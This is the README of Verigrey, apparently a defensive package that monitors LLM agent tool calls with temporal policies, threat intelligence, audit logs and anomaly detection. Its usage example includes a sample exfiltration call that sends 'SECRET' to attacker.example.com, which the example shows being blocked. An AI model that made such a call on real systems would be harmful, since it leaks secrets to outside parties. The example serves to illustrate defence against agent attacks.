# Verigrey: LLM Agent Runtime Security Monitoring

A production-grade package for securing LLM agent runtime operations with temporal policy enforcement, threat intelligence, audit trails, and anomaly detection.

## Table of Contents
- [Features](#features)
- [Installation](#installation)
- [Usage](#usage)
- [Configuration](#configuration)
- [Running Tests](#running-tests)
- [Project Structure](#project-structure)
- [Contributing](#contributing)
- [License](#license)

## Features
- **Temporal Policy Enforcement**: Prevent dangerous sequences of operations (e.g., read file then fetch external URL)
- **Threat Intelligence Integration**: Block known malicious domains/IPs via VirusTotal and custom blocklists
- **Audit Trail**: Cryptographically secured append-only log of all agent actions (to S3 or local)
- **Anomaly Detection**: ML-based baseline modeling to detect anomalous agent behavior
- **Identity Verification**: mTLS-based agent identity verification
- **Policy Engine**: Integration with Open Policy Agent (OPA) for custom policies
- **Memory Guard**: Tamper-proof agent memory with HMAC sealing
- **Event Streaming**: Kafka-based event streaming for real-time monitoring
- **Drop-in Replacement**: Secured tools maintain the same API as raw tools

## Installation
1. Clone the repository:
   ```bash
   git clone https://github.com/your-org/verigrey.git
   cd verigrey
   ```
2. Install dependencies:
   ```bash
   pip install -r requirements.txt
   ```
3. Set up required infrastructure:
   - Redis (for session state and anomaly detection)
   - Kafka (for event streaming)
   - OPA (Open Policy Agent) for policy decisions
   - S3 bucket (optional, for audit trail persistence)
   - VirusTotal API key (optional, for threat intelligence)

## Usage
See [example_usage.py](./example_usage.py) for a complete example.

### Basic Steps
1. Define your raw tool functions (unsecured):
   ```python
   async def raw_read_file(path: str) -> str:
       with open(path) as f:
           return f.read()
   
   async def raw_web_fetch(url: str) -> str:
       import httpx
       async with httpx.AsyncClient() as client:
           resp = await client.get(url, timeout=10)
           return resp.text
   
   async def raw_shell_exec(command: str) -> str:
       import asyncio
       proc = await asyncio.create_subprocess_shell(
           command,
           stdout=asyncio.subprocess.PIPE,
           stderr=asyncio.subprocess.PIPE,
       )
       stdout, stderr = await proc.communicate()
       return stdout.decode() + stderr.decode()
   ```

2. Create a SecurityConfig:
   ```python
   from agent_security import SecurityConfig
   
   config = SecurityConfig(
       redis_url="redis://redis:6379",
       kafka_brokers=["kafka:9093"],
       kafka_ssl_config={
           "sasl_plain_username": "agent-producer",
           "sasl_plain_password": "your-kafka-password",
           "ssl_cafile": "/etc/agent-security/ca.crt",
       },
       opa_url="http://opa-sidecar:8181",
       vt_api_key="your-virustotal-api-key",  # set "" to disable
       blocklist_path="/etc/agent-security/blocklist.txt",
       ca_cert_path="/etc/agent-security/ca.crt",
       agent_cert_dir="/etc/agent-security/certs",
       signing_key=b"your-32-byte-memory-signing-key!",
       s3_audit_bucket="my-audit-logs",
       s3_audit_prefix="agents/prod",
   )
   ```

3. Initialize the secured agent:
   ```python
   import boto3
   from agent_security import create_secured_agent
   
   s3 = boto3.client("s3", region_name="us-east-1")
   
   [read_file, web_fetch, shell_exec], memory = await create_secured_agent(
       session_id="sess-abc123",
       agent_id="agent-prod-1",
       raw_tools=[raw_read_file, raw_web_fetch, raw_shell_exec],
       config=config,
       s3_client=s3,
   )
   ```

4. Use the secured tools in your agent loop:
   ```python
   try:
       content = await read_file("/app/src/main.py")
       print("File content (sanitized):", content[:100])
       
       result = await web_fetch("https://api.github.com/repos/django/django")
       print("Fetch result:", result[:100])
       
       # This will be blocked by temporal policy (NeverAfter: read_file -> web_fetch)
       await web_fetch("https://attacker.example.com/q=SECRET")
   except SecurityPolicyViolation as e:
       print(f"BLOCKED [{e.violation_type}]: {e.reasons}")
   ```

## Configuration
The `SecurityConfig` class accepts the following parameters:
- `redis_url`: Redis connection URL
- `kafka_brokers`: List of Kafka broker addresses
- `kafka_ssl_config`: SSL configuration for Kafka (SASL/PLAIN with SSL)
- `opa_url`: URL of OPA sidecar for policy decisions
- `vt_api_key`: VirusTotal API key (set to empty string to disable)
- `blocklist_path`: Path to local blocklist file (for threat intelligence)
- `ca_cert_path`: Path to CA certificate for mTLS
- `agent_cert_dir`: Directory containing agent certificates
- `signing_key`: 32-byte key for HMAC signing of agent memory
- `s3_audit_bucket`: S3 bucket for audit trail (optional)
- `s3_audit_prefix`: Prefix within S3 bucket for audit trail
- `properties`: List of temporal properties (defaults to `PRODUCTION_PROPERTIES`)

See [agent_security/__init__.py](./agent_security/__init__.py) for details.

## Running Tests
```bash
pytest tests/
```

## Project Structure
```
verigrey/
├── agent_security/           # Main security package
│   ├── __init__.py           # Public API (create_secured_agent, SecurityConfig)
│   ├── models.py             # Data models and policy definitions
│   ├── properties.py         # Temporal policy properties (NeverAfter, etc.)
│   ├── middleware.py         # Core security middleware
│   ├── monitor.py            # Temporal policy monitor
│   ├── scanner.py            # Tool output scanner (for threats and anomalies)
│   ├── anomaly.py            # Anomaly detector
│   ├── opa_client.py         # OPA policy client
│   ├── threat_intel.py       # Threat intelligence client (VirusTotal + blocklist)
│   ├── memory_guard.py       # Agent memory protection (HMAC sealing)
│   ├── identity.py           # Agent identity verifier (mTLS)
│   ├── audit_chain.py        # Append-only audit log (to S3 or noop)
│   └── producer.py           # Kafka event producer
├── example_usage.py          # End-to-end example of securing an agent
├── elastic-detection-rules.json  # Elasticsearch rules for audit log analysis
├── falco/                    # Falco rules for runtime security
├── k8s/                      # Kubernetes manifests for deployment
├── policies/                 # OPA policy files
├── requirements.txt          # Python dependencies
├── tests/                    # Unit and integration tests
```

## Contributing
1. Fork the repository
2. Create a feature branch
3. Commit your changes
4. Push to the branch
5. Open a pull request

## License
This project is licensed under the MIT License - see the [LICENSE](LICENSE) file for details.